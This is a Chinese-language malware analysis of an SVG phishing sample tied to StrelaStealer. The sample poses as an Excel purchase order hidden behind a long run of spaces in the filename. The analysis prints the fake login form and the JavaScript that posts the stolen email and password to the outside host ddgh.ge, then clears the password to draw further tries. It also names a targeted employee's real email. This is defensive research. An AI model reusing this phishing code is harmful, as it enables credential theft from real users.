# [sample] WebSVG_StrelaStealer_180SpacePwdForm_720f11a3（StrelaStealer 关联 180 空格伪 .xls 后缀 SVG 采购单只读邮箱密码框钓鱼实样）

* **攻击类型**：密码框诱导（SVG `<foreignObject>` 内联 XHTML 登录表单 · 超长空格后缀欺骗 + 只读预填企业邮箱 + 异步 POST 外传与报错清密重输）
* **活跃时间与地区**：2025-07-15（MalwareBazaar 首次捕获）· 针对西班牙企业邮箱目标 `bullhost.es`（预填目标邮箱 `jon.uriona@bullhost.es`）· 单页明文 SVG 体积 17,893 字节
* **涉事软件与样本**：伪装平台为 Microsoft Excel；恶意家族归类 `StrelaStealer-SVGPhish`（关联情报标注 `StrelaStealer`）；原始文件名伪装为 `Bullhost_PO2025-789.xls` 后插入 180 余个连续空格再接真实 `.svg` 扩展名；凭据外传端点 `hxxps://ddgh[.]ge/xls/`；SHA-256 `720f11a333da35957e9a650f9ebd27d40515932a859130d004d12aea3048fc51`；本地样本总库路径 `样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/StrelaStealer-SVGPhish_720f11a333da_720f11a333da35957e9a650f9ebd27d40515932a859130d004d12aea3048fc51.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/StrelaStealer-SVGPhish_720f11a333da3595.svg`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：超长空格后缀欺骗投递与采购单模糊底图渲染

* **行为序列与强迫交互**：
  1. 攻击者向目标企业邮箱投递以 `Bullhost_PO2025-789.xls` 开头、后接 180 余个连续空格并隐藏真实 `.svg` 扩展名的钓鱼文件，利用文件名截断将 `.svg` 挤出邮件客户端与系统文件管理器默认可视区域，诱使受害者误以为正在打开 Excel 采购单附件。
  2. 附件在默认浏览器中打开后，SVG `<foreignObject>` 直接渲染完整 XHTML 页面：底层 `.background-table` 绘制标题为 `Bullhost_PO2025-789 - Purchase Order / Item List` 的建材与显示器采购明细表（含 `Portland Cement (50kg bag)`、`Rebar Steel Rod`、`Monitor 24"` 等行项），并通过 CSS `filter: blur(4px)` 进行全局模糊遮罩。
* **真实诱骗原话 / 界面文案**：

> **【背景模糊采购单表格文案】**
> * `"Bullhost_PO2025-789 - Purchase Order"`（采购订单标题：Bullhost_PO2025-789 - 采购订单）
> * `"Item List"`（明细表标题：物料清单）

#### 阶段 2：高仿 Excel 解密认证框与只读锁定企业邮箱强迫输入

* **行为序列与强迫交互**：
  1. 在模糊表格上方居中弹出白色阴影模态框 `.login-box`，顶部嵌入绿色 Microsoft Excel Base64 PNG 图标与 `"Microsoft Excel"` 标题，声明查看 `Bullhost_PO2025-789.xls` 需要进行加密身份认证。
  2. 表单将目标受害者真实工作邮箱 `jon.uriona@bullhost.es` 直接写入 `<input type="email">` 的 `value` 属性，并在脚本加载时执行 `setAttribute('readonly', 'readonly')` 禁止修改邮箱，强迫受害者在该表单中输入企业邮箱密码并点击绿色 `Login` 按钮。
* **真实诱骗原话 / 界面文案**：

> **【前景高仿 Excel 登录认证框文案】**
> * `"Microsoft Excel"`（伪装品牌标题）
> * `"Login to view Bullhost_PO2025-789.xls"`（文档提示：登录以查看 Bullhost_PO2025-789.xls）
> * `"This document has been encrypted to jon.uriona@bullhost.es ,Please proceed with your credentials to authenticate."`（加密认证话术：该文档已加密授权给 jon.uriona@bullhost.es，请使用您的凭据继续验证身份。）
> * `"Enter password"`（密码输入框占位符：输入密码）
> * `"Login"`（绿色提交按钮：登录）

![阶段 1–2 实景（本机实拍）：脱机浏览器渲染该 SVG 样本（SHA-256 前缀 720f11a333da），背景为模糊处理的 Bullhost_PO2025-789 - Purchase Order 采购明细表格，前景叠加 Microsoft Excel 登录弹窗，预填只读邮箱 jon.uriona@bullhost.es、Enter password 输入框及绿色 Login 按钮](../../assets/samples/web/720f11a333da_offline_browser.png)

#### 阶段 3：异步 POST 凭据外传与伪造报错清空密码诱导重输

* **行为序列与强迫交互**：
  1. 受害者点击 `Login` 后，脚本调用 `e.preventDefault()` 拦截默认刷新，先做空值校验（若密码为空则弹出红色错误提示并触发 CSS `@keyframes shake` 抖动动画）。
  2. 校验通过后，脚本构造 `FormData` 并通过 `fetch("https://ddgh[.]ge/xls/", { method: 'POST', body: formData })` 将明文邮箱与密码异步提交至远程收集端点 `ddgh[.]ge/xls/`。
  3. 仅当后端返回 JSON 且 `data.status === 'success'` 时，前端才将 `.background-table` 切换为 `active`（解除模糊）并隐藏登录框；若返回非成功状态或网络请求失败（`.catch()`），脚本分别写入 `"Invalid credentials."` 或 `"Invalid credentials. Input correct details"`，同时立即执行 `passwordInput.value = ''` 清空密码框，诱使受害者误以为输错密码而反复尝试其他常用口令。
* **真实诱骗原话 / 界面文案**：

> **【输入校验与失败重输报错文案】**
> * `"Enter your email address."`（空邮箱报错：请输入您的邮箱地址。）
> * `"Enter your email password."`（空密码报错：请输入您的邮箱密码。）
> * `"Invalid credentials."`（服务端非成功返回报错：凭据无效。）
> * `"Invalid credentials. Input correct details"`（请求异常兜底报错：凭据无效，请输入正确信息）

---

### 真实样本静态逆向与代码对抗特征

* **SVG `<foreignObject>` 全量明文嵌套采购单与登录表单**：不依赖外部模板或框架，17.8 KB 文件内直接完成模糊表格布局、Base64 Excel Logo 与 `<form action="https://ddgh.ge/xls/">` 定义：

```xml
<svg xmlns="http://www.w3.org/2000/svg" width="100%" height="100%" viewBox="0 0 1920 1080">
  <foreignObject width="100%" height="100%">
    <div xmlns="http://www.w3.org/1999/xhtml">
      ...
      <h3>Microsoft Excel</h3>
      <h4>Login to view    Bullhost_PO2025-789.xls</h4>
      <p>This document has been encrypted to jon.uriona@bullhost.es ,Please proceed with your credentials to authenticate.</p>
      <form id="loginForm" method="POST" action="https://ddgh.ge/xls/">
        <input type="email" value="jon.uriona@bullhost.es" id="email" name="email" placeholder="Email" />
        <input type="password" id="passwordInput" name="password" placeholder="Enter password" />
        <button type="submit">Login</button>
      </form>
```

* **只读锁定与异步 `fetch` 失败清密循环**：强制锁定预填邮箱只读，并在 `.catch()` 与非 `success` 分支中统一呈现凭证错误并清空密码输入：

```javascript
document.getElementById('email').setAttribute('readonly', 'readonly');
document.getElementById('loginForm').addEventListener('submit', function (e) {
  e.preventDefault();
  ...
  fetch(form.action, { method: 'POST', body: formData })
    .then(res => res.json())
    .then(data => {
      if (data.status === 'success') {
        document.getElementById('tableBackground').classList.add('active');
        document.getElementById('loginBox').style.display = 'none';
      } else {
        serverError.textContent = 'Invalid credentials.';
        serverError.style.display = 'block';
        passwordInput.value = '';
      }
    })
    .catch(() => {
      serverError.textContent = 'Invalid credentials. Input correct details';
      serverError.style.display = 'block';
      passwordInput.value = '';
    });
});
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页分析报告（本案为 MalwareBazaar 在野捕获单包实样本地静态逆向归档）
* **真实下载样本**：
  * MalwareBazaar 在野捕获实样（捕获日期 `2025-07-15`，SHA-256：`720f11a333da35957e9a650f9ebd27d40515932a859130d004d12aea3048fc51`）
  * 本地样本总库路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/StrelaStealer-SVGPhish_720f11a333da_720f11a333da35957e9a650f9ebd27d40515932a859130d004d12aea3048fc51.zip` 与 `样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/StrelaStealer-SVGPhish_720f11a333da3595.svg`
